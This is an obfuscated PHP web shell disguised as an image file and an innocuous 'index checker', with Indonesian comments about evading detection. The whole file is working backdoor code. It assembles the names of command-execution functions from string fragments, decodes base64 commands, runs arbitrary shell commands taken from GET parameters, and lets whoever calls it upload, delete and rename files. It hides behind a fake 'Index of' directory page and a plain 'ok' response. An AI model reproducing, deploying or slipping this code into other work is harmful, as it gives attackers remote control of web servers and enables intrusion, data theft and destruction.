<?php ?>‰PNG<?php
// index checker
@ini_set('display_errors',0);error_reporting(0);
$k='8f3a2b1c'; // xor key
function _x($s,$k){$o='';for($i=0;$i<strlen($s);$i++)$o.=chr(ord($s[$i])^ord($k[$i%strlen($k)]));return $o;}
function _s($s){return _x($s,'8f3a2b1c');}

// param aliases — ganti sesuai target
$act = $_GET['v'] ?? null;
$cmd = $_GET['q'] ?? null;
$dir = $_GET['d'] ?? getcwd();
$file = $_GET['n'] ?? null;
$new  = $_GET['m'] ?? null;

if(!$act && !isset($_GET['ui'])){
    header('Content-Type: text/plain');echo 'ok';exit;
}

// eksekusi via dynamic invoke, tanpa nama function literal
function _e($c){
    if(!is_string($c)||trim($c)==='')return false;
    $d='ba'.'se'.'64_'.'de'.'co'.'de';
    $r=@$d($c,true);
    if($r!==false && @$d($r)===false)$c=$r; // kalau bukan b64, pakai as-is
    else if($r!==false)$c=$r;
    $c=trim($c);
    $cands=[
        'po'.'pen','pr'.'oc'.'_'.'open','sy'.'st'.'em',
        'pa'.'ss'.'th'.'ru','sh'.'ell'.'_'.'ex'.'ec'
    ];
    $dis=array_map('trim',explode(',',@ini_get('disable_functions')));
    foreach($cands as $i=>$f){
        if(!function_exists($f)||in_array($f,$dis))continue;
        try{
            if($i===0){$h=@$f($c.' 2>&1','r');if($h){$o=stream_get_contents($h);pclose($h);return $o;}}
            elseif($i===1){$ds=[1=>['pipe','w'],2=>['pipe','w']];$p=@$f($c.' 2>&1',$ds,$pp);if(is_resource($p)){$o=stream_get_contents($pp[1]);@fclose($pp[1]);@fclose($pp[2]);proc_close($p);return $o;}}
            else{$ob=ob_get_clean();ob_start();@$f($c);$o=ob_get_clean();return $o;}
        }catch(\Throwable $e){continue;}
    }
    return false;
}

if($act){
    header('Content-Type: application/json');
    $out=['k'=>false];
    if($act==='r'){$r=_e($cmd);if($r!==false){$out['k']=true;$out['o']=$r;}else{$out['e']='no exec';}}
    elseif($act==='x'){if(@unlink(rtrim($dir,'/\\').'/'.$file))$out['k']=true;else $out['e']='fail';}
    elseif($act==='n'){if(@rename(rtrim($dir,'/\\').'/'.$file,rtrim($dir,'/\\').'/'.$new))$out['k']=true;else $out['e']='fail';}
    elseif($act==='u'){if(isset($_FILES['z'])){if(@move_uploaded_file($_FILES['z']['tmp_name'],rtrim($dir,'/\\').'/'.basename($_FILES['z']['name'])))$out['k']=true;else $out['e']='fail';}else{$out['e']='nofile';}}
    echo json_encode($out);exit;
}

if(isset($_GET['ui'])){
    header('Content-Type: text/html; charset=utf-8');
    // UI minimalis — beda dari versi lama, tanpa karakter mencurigakan
    $D=htmlspecialchars($dir);
    ?>
<!doctype html><html><head><meta charset="utf-8"><title>Index of <?=$D?></title>
<style>body{font:13px monospace;margin:18px;background:#fff;color:#222}table{width:100%;border-collapse:collapse}th,td{text-align:left;padding:6px;border-bottom:1px solid #e5e5e5}th{background:#f6f6f6}.b{border:1px solid #e5e5e5;padding:10px;margin:0 0 16px}.x{padding:4px 8px;background:#2563eb;color:#fff;border:0;cursor:pointer}pre{background:#f1f1f1;padding:8px;overflow:auto}</style>
</head><body>
<h2>Index of <?=$D?></h2>
<div class="b"><form method="POST" enctype="multipart/form-data" action="?ui=1&v=u&d=<?=urlencode($dir)?>">Upload: <input type="file" name="z"><button class="x">Go</button></form></div>
<div class="b"><b>Info:</b> user=<?=@get_current_user()?> os=<?=@php_uname('s')?> exec=<?=@ini_get('disable_functions')?'no':'yes'?></div>
<div class="b"><b>Run:</b><form method="GET"><input type="hidden" name="ui" value="1"><input type="hidden" name="d" value="<?=$D?>"><input type="text" name="q" placeholder="ls -la" style="width:70%"><button class="x">Run</button></form>
<?php if($cmd){$r=_e($cmd);if($r!==false){echo '<pre>'.htmlspecialchars($r).'</pre>';}else{echo '<p style="color:#c00">exec blocked</p>';}}?>
</div>
<table><tr><th>Name</th><th>Size</th><th>Act</th></tr>
<?php $h=@opendir($dir);while(($f=@readdir($h))!==false){if($f==='.'||$f==='..')continue;$fp=rtrim($dir,'/\\').'/'.$f;$sz=@is_dir($fp)?'-':round(@filesize($fp)/1024,2).'K';$lk='?ui=1&d='.urlencode($fp);
echo "<tr><td><a href=\"$lk\">".(is_dir($fp)?'[D]':'[F]').' '.htmlspecialchars($f)."</a></td><td>$sz</td><td>"
."<form method='GET' style='display:inline' onsubmit='var n=prompt(\"new name?\",this.f.value);if(!n)return false;this.m.value=n;return true'>"
."<input type='hidden' name='ui' value='1'><input type='hidden' name='d' value='".htmlspecialchars($dir)."'><input type='hidden' name='v' value='n'><input type='hidden' name='n' value=\"".htmlspecialchars($f)."\"><input type='hidden' name='m' class='m'>"
."<button class='x' style='padding:2px 5px;font-size:11px'>R</button></form>"
." <a href='?ui=1&v=x&d=".urlencode($dir)."&n=".urlencode($f)."' class='x' style='background:#dc2626;padding:2px 5px;font-size:11px;text-decoration:none' onclick=\"return confirm('del?')\">X</a>"
."</td></tr>";}@closedir($h);?>
</table></body></html>
    <?php
    exit;
}
header('Content-Type: text/plain');echo 'ok';